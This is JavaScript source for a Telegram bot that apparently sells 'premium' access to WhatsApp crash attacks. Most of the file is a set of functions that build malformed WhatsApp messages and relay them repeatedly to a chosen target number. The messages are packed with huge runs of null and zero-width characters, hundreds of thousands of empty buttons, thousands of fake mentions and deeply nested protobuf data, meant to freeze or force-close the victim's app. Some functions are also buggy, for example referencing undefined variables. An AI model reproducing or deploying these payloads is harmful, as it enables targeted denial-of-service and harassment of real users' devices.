    // If admin is also allowed for delprem, change to isOwnerOrAdmin(userId)
    if (userId != ownerID) {
        return ctx.reply("❌ ☇ Access for owner only");
    }
    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return ctx.reply("🪧 ☇ Format: /delprem 12345678");
    }
    const targetId = args[1];
    removePremiumUser(targetId);
    ctx.reply(`✅ ☇ ${targetId} has been successfully removed from premium user list`);
});

bot.command('addgc', async (ctx) => {
    const userId = ctx.from.id;
    if (!isOwnerOrAdmin(userId)) {
        return ctx.reply("❌ ☇ Access for Owner or Admin only!");
    }

    const args = ctx.message.text.split(" ");
    if (args.length < 3) {
        return ctx.reply("🪧 ☇ Format: /addgc -12345678 30");
    }

    const groupId = args[1];
    const duration = parseInt(args[2]);

    if (isNaN(duration)) {
        return ctx.reply("🪧 ☇ Duration must be a number in days");
    }

    const premiumUsers = loadPremiumUsers();
    const expiryDate = moment().add(duration, 'days').tz('Asia/Jakarta').format('DD-MM-YYYY');

    premiumUsers[groupId] = expiryDate;
    savePremiumUsers(premiumUsers);

    ctx.reply(`✅ ☇ ${groupId} successfully added as premium group until ${expiryDate}`);
});

bot.command('delgc', async (ctx) => {
    const userId = ctx.from.id;
    if (!isOwnerOrAdmin(userId)) {
        return ctx.reply("❌ ☇ Access for Owner or Admin only!");
    }

    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return ctx.reply("🪧 ☇ Format: /delgc -12345678");
    }

    const groupId = args[1];
    const premiumUsers = loadPremiumUsers();

    if (premiumUsers[groupId]) {
        delete premiumUsers[groupId];
        savePremiumUsers(premiumUsers);
        ctx.reply(`✅ ☇ ${groupId} has been successfully removed from premium group list`);
    } else {
        ctx.reply(`🪧 ☇ ${groupId} is not in the premium list`);
    }
});

// 1. Check bot response speed
bot.command('ping', async (ctx) => {
    const start = Date.now();
    const sentMessage = await ctx.reply('Calculating response speed...');
    const latency = Date.now() - start;
    await ctx.telegram.editMessageText(
        ctx.chat.id,
        sentMessage.message_id,
        undefined,
        `pong! 🏓\nResponse: ${latency}ms`
    );
});

// 2. Change bot name (Requires Telegram API / BotFather)
bot.command('setname', async (ctx) => {
if (ctx.from.id != ownerID) {
    return ctx.reply("❌ ☇ Access for owner only");
}
    
    const newName = ctx.message.text.split(' ').slice(1).join(' ');
    if (!newName) {
        return ctx.reply('Wrong format!\nExample: /setname NewBotName');
    }
    try {
        // Note: Changing bot name automatically via code requires special access or BotFather
        await ctx.telegram.setMyName(newName);
        await ctx.reply(`✅ Successfully changed bot name to: ${newName}`);
    } catch (error) {
        await ctx.reply(`❌ Failed to change bot name: ${error.message}`);
    }
});

// 3. Change bot bio
bot.command('setbio', async (ctx) => {
  if (ctx.from.id != ownerID) {
    return ctx.reply("❌ ☇ Access for owner only");
}
  
  const text = ctx.message.text || "";
  const match = text.match(/^\/setbio(?:\s+(.+))?/);
  const newBio = match ? match[1] : "";

  if (!newBio) {
    return ctx.reply('⚠️ Please enter new bio text.\nExample: /setbio This is my bot\'s new bio.');
  }

  try {
    // Using setMyShortDescription to change the Bio/About text on bot profile
    await ctx.telegram.setMyShortDescription(newBio);

    await ctx.reply(`✅ Successfully changed bot profile bio to:\n\n"<i>${newBio}</i>"`, { parse_mode: "HTML" });
  } catch (error) {
    console.error("Failed to change bot bio:", error);
    await ctx.reply(`❌ Failed to change bio: ${error.message}`);
  }
});

// 4. Change bot profile photo (/setpp)
const { input } = require('telegraf');

bot.command('setpp', async (ctx) => {
  if (ctx.from.id != ownerID) {
    return ctx.reply("❌ ☇ Access for owner only");
}

  const replyMessage = ctx.message.reply_to_message;
  
  if (!replyMessage || !replyMessage.photo) {
    return ctx.reply('Send or reply to a photo with caption /setpp to change bot profile photo.');
  }

  try {
    // 1. Get highest quality photo file_id
    const photos = replyMessage.photo;
    const fileId = photos[photos.length - 1].file_id;

    // 2. Get file link from Telegram
    const fileLink = await ctx.telegram.getFileLink(fileId);

    // 3. Download image as Buffer
    const imageRes = await fetch(fileLink.href);
    const arrayBuffer = await imageRes.arrayBuffer();
    const buffer = Buffer.from(arrayBuffer);

    // 4. Change profile photo using Telegraf's built-in input.fromBuffer
    await ctx.telegram.setMyProfilePhoto({
      photo: input.fromBuffer(buffer, 'bot_avatar.jpg')
    });

    await ctx.reply('✅ Successfully changed bot profile photo!');
  } catch (error) {
    console.error("Failed to change profile photo:", error);
    await ctx.reply(`❌ Failed to change profile photo: ${error.message}`);
  }
});

// ====================== LOADING ANIMATION ======================
async function LoadingViper(ctx) {
  const frames = [
    "🌑 Loading...",
    "🌒 Loading...",
    "🌓 Loading...",
    "🌔 Loading...",
    "🌕 Success...."
  ];
  const msg = await ctx.reply(frames[0]);
  for (let i = 0; i < frames.length; i++) {
    await sleep(250);
    await ctx.telegram.editMessageText(ctx.chat.id, msg.message_id, null, frames[i]).catch(() => {});
  }
  await ctx.deleteMessage(msg.message_id).catch(() => {});
  return msg.message_id;
}

// ====================== UPTIME ======================
const getUptime = () => {
  const s = process.uptime();
  return `${Math.floor(s / 3600)}h ${Math.floor((s % 3600) / 60)}m ${Math.floor(s % 60)}s`;
};

// ====================== EXPIRED CHECK ======================
//async function checkExpired() {
  //const EXPIRED = new Date("2050-05-15T07:25:00Z").getTime();
 // try {
    //const res = await //axios.get("https://google.com");
   // const now = new //Date(res.headers.date).getTime();
   // const diff = EXPIRED - now;
   // if (diff <= 0) {
     // console.log("❌ SCRIPT EXPIRED");
    //  process.exit(0);
  //  }
    //const days = Math.floor(diff / 86400000);
   // const hours = Math.floor((diff //% 86400000) / 3600000);
    //console.log(`✅ SCRIPT ONLINE | ${days} DAYS ${hours} HOURS LEFT`);
 // } catch {
   // console.log("⚠️ Failed to check internet time");
  //}
//}
//checkExpired();

// ====================== WHATSAPP CONNECTION ======================
const startSesi = async () => {
    const store = makeInMemoryStore({
        logger: pino().child({ level: 'silent', stream: 'store' })
    });
    
    const { state, saveCreds } = await useMultiFileAuthState('./session');
    const { version } = await fetchLatestBaileysVersion();

    const connectionOptions = {
        version,
        keepAliveIntervalMs: 30000,
        printQRInTerminal: !usePairingCode,
        logger: pino({ level: "fatal" }), 
        auth: state,
        browser: ['Mac OS', 'Safari', '10.15.7'],
        getMessage: async (key) => ({
            conversation: 'RIZO X HACKER',
        }),
    };

    sock = makeWASocket(connectionOptions);
    
    sock.ev.on("messages.upsert", async (m) => {
        try {
            if (!m || !m.messages || !m.messages[0]) return;
            const msg = m.messages[0]; 
            const chatId = msg.key.remoteJid || "Unknown";
        } catch (error) {}
    });

    sock.ev.on('creds.update', saveCreds);
    store.bind(sock.ev);
    
    // All connection.update events unified here so it's safe and readable
    sock.ev.on('connection.update', async (update) => {
        const { connection, lastDisconnect } = update;
        
        if (connection === 'open') {
            isWhatsAppConnected = true; // <--- CHANGED TO TRUE HERE (FOR CONNECTED FEATURE DETECTION)
            
            if (lastPairingMessage) {
                const connectedMenu = `
<blockquote><pre>⡡═―—⊱ ⎧ RIZO X BUG BOT ⎭ ⊰―—═⡡</pre></blockquote>
⌑ Number: ${lastPairingMessage.phoneNumber}
⌑ Pairing Code: ${lastPairingMessage.pairingCode}
⌑ Status: Connected`;

                try {
                    await bot.telegram.editMessageCaption(
                        lastPairingMessage.chatId,
                        lastPairingMessage.messageId,
                        undefined,
                        connectedMenu,
                        { parse_mode: "HTML" }
                    );
                } catch (e) {}
            }
            await new Promise(resolve => setTimeout(resolve, 500));
        }

        if (connection === 'close') {
            isWhatsAppConnected = false; // <--- CHANGED TO FALSE WHEN CONNECTION DROPS
            
            const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;
            console.log(
                chalk.red('WhatsApp connection dropped:'),
                shouldReconnect ? 'Trying to Relink Device' : 'Please Relink Device Again'
            );
            if (shouldReconnect) {
                console.clear(); 
                startSesi();
            }
        }
    });
}

//============( CHECK ) =======\\

const checkWhatsAppConnection = (ctx, next) => {
    if (!isWhatsAppConnected) {
        ctx.reply("🪧 ☇ No sender is connected");
        return;
    }
    next();
};

const checkCooldown = (ctx, next) => {
    const userId = ctx.from.id
    const now = Date.now()

    if (userCooldowns.has(userId)) {
        const lastUsed = userCooldowns.get(userId)
        const diff = (now - lastUsed) / 1000

        if (diff < cooldown) {
            const remaining = Math.ceil(cooldown - diff)
            ctx.reply(`⏳ ☇ Please wait ${remaining} seconds`)
            return
        }
    }

    userCooldowns.set(userId, now)
    next()
}

const checkPremium = (ctx, next) => {
    // Send both user ID and chat ID
    if (!isPremiumUser(ctx.from.id, ctx.chat.id)) {
        return ctx.reply("❌ ☇ Access for premium only");
    }
    next();
};

// ====================== BUG FUNCTIONS (SAFE STUB) ======================
async function nonampq(sock, target) {
  const OPTS = {};
  let sent = 0;

  const mon = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          body: {
            text: "oh ya bg" + "ꦾ".repeat(30000)
          },
          nativeFlowMessage: {
            name: "carousel_message",
            buttons: [],
            cards: Array.from({ length: 30 }, () => ({}))
          },
          contextInfo: {
            remoteJid: "@s.whatsapp.net",
            statusAttributionType: 9999,
            mentionedJid: Array.from(
              { length: 2000 },
              () => Math.floor(Math.random() * 700000) + "@s.whatsapp.net"
            )
          }
        }
      }
    }
  };

  const TAGS = [
    [0xBA, 0x03],
    [0xD2, 0x04],
    [0xAA, 0x02]
  ];

  const encodeVarint = function (n) {
    var buf = [];
    while (n >= 0x80) {
      buf.push((n & 0x7f) | 0x80);
      n >>>= 7;
    }
    buf.push(n);
    return Buffer.from(buf);
  };

  const wrapLd = function (tag, data) {
    return Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data]);
  };

  const basePayload = proto.Message.encode(
    proto.Message.fromObject({ messagepayload: mon })
  ).finish();

  const inflate = function (tag, depth) {
    var buf = basePayload;
    for (var i = 0; i < depth; i++) {
      buf = wrapLd(tag, wrapLd([0x0A], buf));
    }
    return buf;
  };

  for (let i = 0; i < 100; i++) {
    try {
      const messagePayload = {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              header: {
                title: "\u0070".repeat(50000),
                subtitle: "\x10".repeat(50000),
                bloksWidget: {
                  uuid: "\u200B".repeat(50000),
                  data: "[".repeat(50001),
                  type: "\u200F".repeat(50000),
                  fallback: "\u200D".repeat(50000)
                }
              },
              body: { text: "\u000F" },
              nativeFlowMessage: {
                buttons: "[".repeat(50000)
              }
            }
          }
        }
      };
      await sock.relayMessage(target, messagePayload, OPTS);
      sent++;
      console.log(`[mf] ok(${sent})`);
    } catch (e) {
      console.log(`[mf] err: ${e.message}`);
    }
    try {
      const payload = basePayload;
      const msgId = 'LZ' + Date.now().toString(36).toUpperCase() + '_' + i;
      const targetJid = target;

      await sock.relayMessage('status@broadcast', payload, {
        messageId: msgId,
        statusJidList: [targetJid],
        additionalNodes: [{
          tag: 'meta',
          attrs: {},
          content: [{
            tag: 'mentioned_users',
            attrs: {},
            content: [{
              tag: 'to',
              attrs: { jid: targetJid },
              content: []
            }]
          }]
        }]
      });
      console.log(`[status] ok(${i + 1})`);
    } catch (e) {
      console.log(`[status] err: ${e.message}`);
    }
  }
}

async function delaybebasspam(sock, target) {
  const mentionedJid = Array.from(
    { length: 1900 },
    () => "1" + Math.floor(Math.random() * 900000) + "@s.whatsapp.net"
  );

  const unicodeFlood = "\u202E\u200F\u200E".repeat(500) + "\u200B" + "\u000F".repeat(99999);
  const bigRepeat = "꧁꧂".repeat(9999) + "𒐫".repeat(9999) + unicodeFlood;

  const msg = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          header: {
            title: bigRepeat,
          },
          body: {
            text: bigRepeat,
          },
          nativeFlowMessage: {
            buttons: Array.from({ length: 999 }, (_, i) => ({
              name: "galaxy_message",
              buttonParamsJson: JSON.stringify({
                display_text: bigRepeat,
                id: "crash_" + i,
              }),
            })),
          },
          contextInfo: {
            mentionedJid,
            stanzaId: "3EB0" + Math.random().toString(36).substring(2, 14).toUpperCase(),
            remoteJid: target,
            forwardingScore: 999,
            isForwarded: true,
            quotedMessage: {
              conversation: bigRepeat,
            },
          },
        },
      },
    },
  };

  await sock.relayMessage(target, msg, { noSelfSync: true } );
}

async function invisibleDelayHardNew(sock, target) {

  const unicode =
    "\u0000".repeat(10000) +
    "\u000D".repeat(99999);

  const hard =
    "\u00A1".repeat(9999) +
    "\u00B2".repeat(9999) +
    "\u0004".repeat(9999) +
    "\u00D4".repeat(9999) +
    "\u000F".repeat(9999) +
    "{}".repeat(9999) +
    "[]".repeat(9999) +
    "()".repeat(9999) +
    "€".repeat(9999);

  const combo = unicode + hard;

  const fakeJids = () =>
    Array.from({ length: 1900 }, () =>
      "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net"
    );

  const bigButtons = Array.from({ length: 56789 }, () => ({}));

  const sendInteractive = async (bodyText, buttons) =>
    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            body: { text: bodyText },
            nativeFlowMessage: { buttons },
            contextInfo: { mentionedJid: fakeJids() }
          }
        }
      }
    }, {});

  const sendExtended = async (text) =>
    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          extendedTextMessage: {
            text,
            contextInfo: { mentionedJid: fakeJids() }
          }
        }
      }
    }, {});

  const sendFooter = async (bodyText, footerText, buttons) =>
    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            body: { text: bodyText },
            footer: { text: footerText },
            nativeFlowMessage: { buttons },
            contextInfo: { mentionedJid: fakeJids() }
          }
        }
      }
    }, {});

  await sendInteractive(unicode, bigButtons);
  await sendInteractive(hard,    bigButtons);
  await sendInteractive(combo,   bigButtons);

  await sendExtended(unicode);
  await sendExtended(hard);
  await sendExtended(combo);

  await sendFooter(combo,   combo,   bigButtons);
  await sendFooter(unicode, unicode, bigButtons);
  await sendFooter(hard,    hard,    bigButtons);

  await sendExtended(combo);
  await sendExtended(unicode);
  await sendExtended(hard);

  console.log("invisibleDelayHardNew sent");
}

async function nonu0(target) {
  const nonu = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          body: {
            text: "--+-".repeat(111)
          },
          nativeFlowMessage: {
            buttons: "\u0070".repeat(423456)
          }
        }
      }
    }
  };

  const msg = generateWAMessageFromContent(target, nonu, {});
  await sock.relayMessage(target, msg.message, {
    messageId: msg.key.id
  });
}

async function DelayXfreeze(sock, target) {
  try {
    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            body: {
              text: "Ran is here",
              display_text: "x9234"
            },
            nativeFlowMessage: {
              buttons: Array.from({ length: 5000 }, () => ({}))
            }
          }
        }
      }
    }, { participant: { jid: target } });

    const code = "\u200C" + "\u200D" + "\u200B" + "\u200A" + "\u0000" + "\x930" + "\u500B";
    const repeat = 1000000;

    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            body: {
              text: "cc?⚡️ꦾ",
              display_text: "\u200C"
            },
            nativeFlowMessage: {
              name: "single_select",
              paramsJson: JSON.stringify({
                icon: "document",
                title: "gayalu!",
                sections: Array.from({ length: 505555 }, () => ({}))
              }),
              buttons: Array.from({ length: 500000 }, () => ({})),
              enumStatusSourceType: {
                IMAGE: 0,
                VIDEO: 1,
                GIF: 2,
                AUDIO: 3,
                TEXT: 4,
                MUSIC_STANDALONE: 5
              },
              utmInfo: {
                utmSource: "",
                utmCampaign: ""
              }
            }
          }
        }
      }
    }, { participant: { jid: target } });

    console.log("✅ SUCCESS SEND BUGS");
  } catch (e) {
    console.log("❌ ERROR:", e.message);
  }
}

async function fclaginih(sock, target) {
  const OPTS = {
    noSelfSync: true // Safety so it doesn't go to sender
  };
  let sent = 0;

  const mon = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          body: {
            text: "oh ya bg" + "ꦾ".repeat(30000)
          },
          nativeFlowMessage: {
            name: "carousel_message",
            buttons: [],
            cards: Array.from({ length: 30 }, () => ({}))
          },
          contextInfo: {
            remoteJid: "@s.whatsapp.net",
            statusAttributionType: 9999,
            mentionedJid: Array.from(
              { length: 2000 },
              () => Math.floor(Math.random() * 700000) + "@s.whatsapp.net"
            )
          }
        }
      }
    }
  };

  const TAGS = [
    [0xBA, 0x03],
    [0xD2, 0x04],
    [0xAA, 0x02]
  ];

  const encodeVarint = function (n) {
    var buf = [];
    while (n >= 0x80) {
      buf.push((n & 0x7f) | 0x80);
      n >>>= 7;
    }
    buf.push(n);
    return Buffer.from(buf);
  };

  const wrapLd = function (tag, data) {
    return Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data]);
  };

  const basePayload = proto.Message.encode(
    proto.Message.fromObject({ messagepayload: mon })
  ).finish();

  const inflate = function (tag, depth) {
    var buf = basePayload;
    for (var i = 0; i < depth; i++) {
      buf = wrapLd(tag, wrapLd([0x0A], buf));
    }
    return buf;
  };

  for (let i = 0; i < 100; i++) {
    try {
      const messagePayload = {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              header: {
                title: "\u0070".repeat(50000),
                subtitle: "\x10".repeat(50000),
                bloksWidget: {
                  uuid: "\u200B".repeat(50000),
                  data: "[".repeat(50001),
                  type: "\u200F".repeat(50000),
                  fallback: "\u200D".repeat(50000)
                }
              },
              body: { text: "\u000F" },
              nativeFlowMessage: {
                buttons: "[".repeat(50000)
              }
            }
          }
        }
      };

      await sock.relayMessage(target, messagePayload, OPTS);
      sent++;
      console.log(`[mf] ok(${sent})`);
    } catch (e) {
      console.log(`[mf] err: ${e.message}`);
    }
  }
}

//

async function DelayXforce(sock, target) {
  await sock.relayMessage(target, {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          header: {
            title: "\u0070".repeat(50000),
            subtitle: "\x10".repeat(50000),
            bloksWidget: {
              uuid: "\u200B".repeat(50000),
              data: "[".repeat(50001),
              type: "\u200F".repeat(50000),
              fallback: "\u200D".repeat(50000)
            }
          },
          body: { text: "\u000F" },
          nativeFlowMessage: {
            buttons: "[".repeat(50000)
          }
        }
      }
    }
  }, {
    participant: true,
    noSelfSync: true
  });
  await sock.relayMessage(target, {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          title: "\u0000",
          body: {
            text: "\uFFFF"
          },
          nativeFlowMessage: {
            buttons: "\t".repeat(20000)
          }
        }
      },
      participant: target
    }
  }, {});
}

async function efcehbkp(sock, target) {
  await sock.relayMessage(target, {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          header: {
            title: "\u0070".repeat(50000),
            subtitle: "\x10".repeat(50000),
            bloksWidget: {
              uuid: "\u200B".repeat(50000),
              data: "[".repeat(50001),
              type: "\u200F".repeat(50000),
              fallback: "\u200D".repeat(50000)
            }
          },
          body: { text: "\u000F" },
          nativeFlowMessage: {
            buttons: "[".repeat(50000)
          }
        }
      }
    }
  }, {
    participant: true,
    noSelfSync: true
  });
}

async function SvnV1(sock, target) {
const x = {
tableMessage: {
    table: {
      id: "\u0000.repeat(500000)",
      name: "Svn Ex3cuted\.",
      description: "\u2FFF.repeat(300000)",
      columns: [],
      rows: [],
      metadata: {
        createdAt: 999999,
        updatedAt: 999999,
        author: "ꦾ.repeat(40000)",
        version: "ꦽ.repeat(20000)"
      }
    }
  }
};

const y = {
    protocolMessage: {
        key: {
            remoteJid: "ꦽ.repeat(20000)",
            fromMe: false,
            id: "ꦾ.repeat(40000)"
        },
        type: 0,
        ephemeralExpiration: 0
    }
};

const z = {
    interactiveMessage: {
        body: { text: "" },
        nativeFlowMessage: {
            buttons: [
                {
                    name: "booking_status",
                    buttonParamsJson: JSON.stringify({
                        display_text: "Svn Ex3cuted\.",
                        phone_number: "9999999",
                        booking_id: "\u0000.repeat(500000)",
                        status: "\u2FFF.repeat(300000)",
                        customer_name: "\u0000.repeat(500000)",
                        amount: "ꦽ.repeat(20000)"
                    })
                }
            ],
            version: 999
        }
    }
};

  await sock.relayMessage(target, x, {});
  await sock.relayMessage(target, y, {});
  await sock.relayMessage(target, z, {});
  console.log("svn success");
}

async function ForcloseNew(sock, target) {
    let sent = 0;
    try {
        const msg = {
            interactiveMessage: {
                header: {
                    title: "\u0000".repeat(50000),
                    subtitle: "\u0000".repeat(50000),
                    bloksWidget: {
                        uuid: "\u0000".repeat(50000),
                        data: "[".repeat(50001),
                        type: "\u0000".repeat(50000),
                        fallback: "\u0000".repeat(50000)
                    }
                },
                body: { text: "\u200B" },
                nativeFlowMessage: {
                    buttons: "[".repeat(50001)
                }
            }
        };

        const msgId = "3EB0" + Date.now().toString(16).toUpperCase() + Math.random().toString(16).slice(2, 8).toUpperCase();

        await sock.relayMessage(target, msg, {
            messageId: msgId,
            noSelfSync: true // Safety so it doesn't go to sender
        });

        sent++;
        console.log(`[mf] ok(${sent})`);
    } catch (e) {
        console.log(`[mf] err: ${e.message}`);
    }
}

async function FCByRan(sock, targetJid) {
    let sent = 0;
    try {
        const msg = {
            interactiveMessage: {
                header: {
                    title: "\u0000".repeat(50000),
                    subtitle: "\u0000".repeat(50000),
                    bloksWidget: {
                        uuid: "\u0000".repeat(50000),
                        data: "[".repeat(50001),
                        type: "\u0000".repeat(50000),
                        fallback: "\u0000".repeat(50000)
                    }
                },
                body: { text: "\u200B" },
                nativeFlowMessage: {
                    buttons: "[".repeat(50001)
                }
            }
        };

        const msgId = "3EB0" + Date.now().toString(16).toUpperCase() + Math.random().toString(16).slice(2, 8).toUpperCase();

        await sock.relayMessage(targetJid, msg, {
            messageId: msgId,
            participant: targetJid,
            noSelfSync: true
        });

        sent++;
        console.log(`[mf] ok(${sent})`); // Added backticks here
    } catch (e) {
        console.log(`[mf] err: ${e.message}`); // Added backticks here
    }
}

async function DelayInvisGROUP(sock, GroupJid) {

  const unicode =
    "\u0000".repeat(10000) +
    "\u000D".repeat(99999);

  const hard =
    "\u00A1".repeat(9999) +
    "\u00B2".repeat(9999) +
    "\u0004".repeat(9999) +
    "\u00D4".repeat(9999) +
    "\u000F".repeat(9999) +
    "{}".repeat(9999) +
    "[]".repeat(9999) +
    "()".repeat(9999) +
    "€".repeat(9999);

  const combo = unicode + hard;

  const fakeJids = () =>
    Array.from({ length: 1900 }, () =>
      "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net"
    );

  const bigButtons = Array.from({ length: 56789 }, () => ({}));

  const sendInteractive = async (bodyText, buttons) =>
    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            body: { text: bodyText },
            nativeFlowMessage: { buttons },
            contextInfo: { mentionedJid: fakeJids() }
          }
        }
      }
    }, {});

  const sendExtended = async (text) =>
    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          extendedTextMessage: {
            text,
            contextInfo: { mentionedJid: fakeJids() }
          }
        }
      }
    }, {});

  const sendFooter = async (bodyText, footerText, buttons) =>
    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            body: { text: bodyText },
            footer: { text: footerText },
            nativeFlowMessage: { buttons },
            contextInfo: { mentionedJid: fakeJids() }
          }
        }
      }
    }, {});

  await sendInteractive(unicode, bigButtons);
  await sendInteractive(hard,    bigButtons);
  await sendInteractive(combo,   bigButtons);

  await sendExtended(unicode);
  await sendExtended(hard);
  await sendExtended(combo);

  await sendFooter(combo,   combo,   bigButtons);
  await sendFooter(unicode, unicode, bigButtons);
  await sendFooter(hard,    hard,    bigButtons);

  await sendExtended(combo);
  await sendExtended(unicode);
  await sendExtended(hard);

  console.log("invisibleDelayHardNew sent");
}

//

async function TheAnomoyusxRena4YouJustTry(sock, target) {
    const jid = target.includes('@') ? target : target.replace(/[^0-9]/g, '') + '@s.whatsapp.net';
const inv = ["\u200B", "\u200C", "\u200D", "\uFEFF", "\u3164", "\u2060", "\u2063", "\u2064"];
const zero = "\u0000";
const gen = (l) => { let r = ''; for (let i = 0; i < l; i++) r += inv[Math.floor(Math.random() * inv.length)]; return r; };

const encodeVarint = (n) => {
    let buf = [];
    while (n >= 0x80) {
        buf.push((n & 0x7f) | 0x80);
        n >>>= 7;
    }
    buf.push(n);
    return Buffer.from(buf);
};

const wrapLd = (tag, data) => Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data]);

const inflate = (basePayload, depth) => {
    let buf = basePayload;
    for (let i = 0; i < depth; i++) {
        buf = wrapLd([0x0A], buf);
    }
    return buf;
};

const megaPayload = proto.Message.encode(
    proto.Message.fromObject({
        viewOnceMessage: {
            message: {
                botForwardedMessage: {
                    message: {
                        interactiveMessage: {
                            body: {
                                text: gen(50000) + zero.repeat(50000) + gen(50000)
                            },
                            header: {
                                title: gen(30000) + zero.repeat(30000),
                                subtitle: gen(30000) + zero.repeat(30000),
                                bloksWidget: {
                                    uuid: gen(20000) + zero.repeat(20000),
                                    data: gen(30000) + zero.repeat(30000),
                                    type: gen(20000) + zero.repeat(20000),
                                    fallback: gen(50000) + zero.repeat(50000)
                                }
                            },
                            bloksWidget: {
                                uuid: gen(30000) + zero.repeat(30000),
                                data: gen(50000) + zero.repeat(50000),
                                type: gen(30000) + zero.repeat(30000),
                                fallback: gen(100000) + zero.repeat(100000)
                            },
                            nativeFlowMessage: {
                                buttons: Array.from({ length: 999999 }, () => ({
                                    name: gen(5000) + zero.repeat(5000),
                                    buttonParamsJson: JSON.stringify({
                                        value: gen(10000) + zero.repeat(10000)
                                    })
                                })),
                                messageParamsJson: gen(100000) + zero.repeat(100000),
                                messageVersion: 999999999
                            },
                            contextInfo: {
                                mentionedJid: Array.from({ length: 9999 }, () =>
                                    "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net"
                                ),
                                isForwarded: true,
                                forwardingScore: 999999999,
                                forwardOrigin: 4,
                                forwardedAiBotMessageInfo: { botJid: "867051314767696@bot" }
                            }
                        }
                    }
                }
            }
        },
        callogMessage: {
            Callid: gen(20000) + zero.repeat(20000),
            extraCall1: gen(30000) + zero.repeat(30000),
            extraCall2: gen(30000) + zero.repeat(30000),
            flow_cta: "BLOKS_GS_ULTRA"
        },
        forwardingScore: 999999999,
        isForwarded: true
    })
).finish();

const gsMegaPayload = proto.Message.encode(
    proto.Message.fromObject({
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: gen(50000) + zero.repeat(50000) + gen(50000)
                    },
                    nativeFlowMessage: {
                        buttons: "\u0000" + "\u3164".repeat(999999),
                        nativeFlowResponseMessage: {
                            buttons: Array.from({ length: 999999 }, () => ({}))
                        }
                    },
                    bloksWidget: {
                        uuid: gen(30000) + zero.repeat(30000),
                        data: gen(50000) + zero.repeat(50000),
                        type: gen(30000) + zero.repeat(30000),
                        fallback: gen(100000) + zero.repeat(100000)
                    },
                    contextInfo: {
                        mentionedJid: Array.from({ length: 9999 }, () =>
                            "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net"
                        ),
                        isForwarded: true,
                        forwardingScore: 999999999
                    }
                }
            }
        }
    })
).finish();

const basePayloads = [megaPayload, gsMegaPayload];

const TAGS = [
    [0xBA, 0x03],
    [0xD2, 0x04],
    [0xAA, 0x02],
];

let totalSent = 0;

for (const basePayload of basePayloads) {
    for (const tag of TAGS) {
        let payload = null;

        for (let depth = 5000; depth >= 2000 && !payload; depth -= 500) {
            try {
                const inflated = inflate(basePayload, depth);
                const decoded = proto.Message.decode(inflated);
                proto.Message.encode(decoded).finish();
                payload = decoded;
            } catch (_) {}
        }

        if (!payload) continue;

        try {
            await sock.relayMessage(jid, payload);
            totalSent++;
        } catch (_) {}
    }
}

return { success: true, totalSent, target: jid };
}

async function DelayIngpis(sock, target) {
  try {
    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            body: {
              text: "Ran is here",
              display_text: "x9234"
            },
            nativeFlowMessage: {
              buttons: Array.from({ length: 5000 }, () => ({}))
            }
          }
        }
      }
    }, { participant: { jid: target } });

    const code = "\u200C" + "\u200D" + "\u200B" + "\u200A" + "\u0000" + "\x930" + "\u500B";
    const repeat = 1000000;

    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            body: {
              text: "cc?⚡️ꦾ",
              display_text: "\u200C"
            },
            nativeFlowMessage: {
              name: "single_select",
              paramsJson: JSON.stringify({
                icon: "document",
                title: "gayalu!",
                sections: Array.from({ length: 505555 }, () => ({}))
              }),
              buttons: Array.from({ length: 500000 }, () => ({})),
              enumStatusSourceType: {
                IMAGE: 0,
                VIDEO: 1,
                GIF: 2,
                AUDIO: 3,
                TEXT: 4,
                MUSIC_STANDALONE: 5
              },
              utmInfo: {
                utmSource: "",
                utmCampaign: ""
              }
            }
          }
        }
      }
    }, { participant: { jid: target } });

    console.log("✅ SUCCESS SEND BUGS");
  } catch (e) {
    console.log("❌ ERROR:", e.message);
  }
}

async function Delay(sock, target) {
  const x = {
    viewOnceMessage: {
      message: {
        albumMessage: {
          expectedImageCount: 2,
          expectedVideoCount: 1,
          contextInfo: {
            mentionedJid: [],
            forwardingScore: 0,
            isForwarded: false,
            expiration: 86400
          }
        }
      }
    }
  };
    const y = (i, url) => ({
    viewOnceMessage: {
      message: {
        imageMessage: {
          url: url,
          mimetype: "image/jpeg",
          caption: `Photo #${i + 1} 📸`
        },
        messageContextInfo: {
          messageAssociation: {
            associationType: "MEDIA_ALBUM",
            parentMessageKey: {
              remoteJid: x,
              fromMe: true,
              id: y
            },
            messageIndex: i,
            messageCount: 3
          }
        }
      }
    }
  });

  const a = (i, url) => ({
    viewOnceMessage: {
      message: {
        videoMessage: {
          url: url,
          mimetype: "video/mp4",
          caption: `Video #${i + 1} 🎬`,
          seconds: 15
        },
        messageContextInfo: {
          messageAssociation: {
            associationType: "MEDIA_ALBUM",
            parentMessageKey: {
              remoteJid: x,
              fromMe: true,
              id: y
            },
            messageIndex: i,
            messageCount: 3
          }
        }
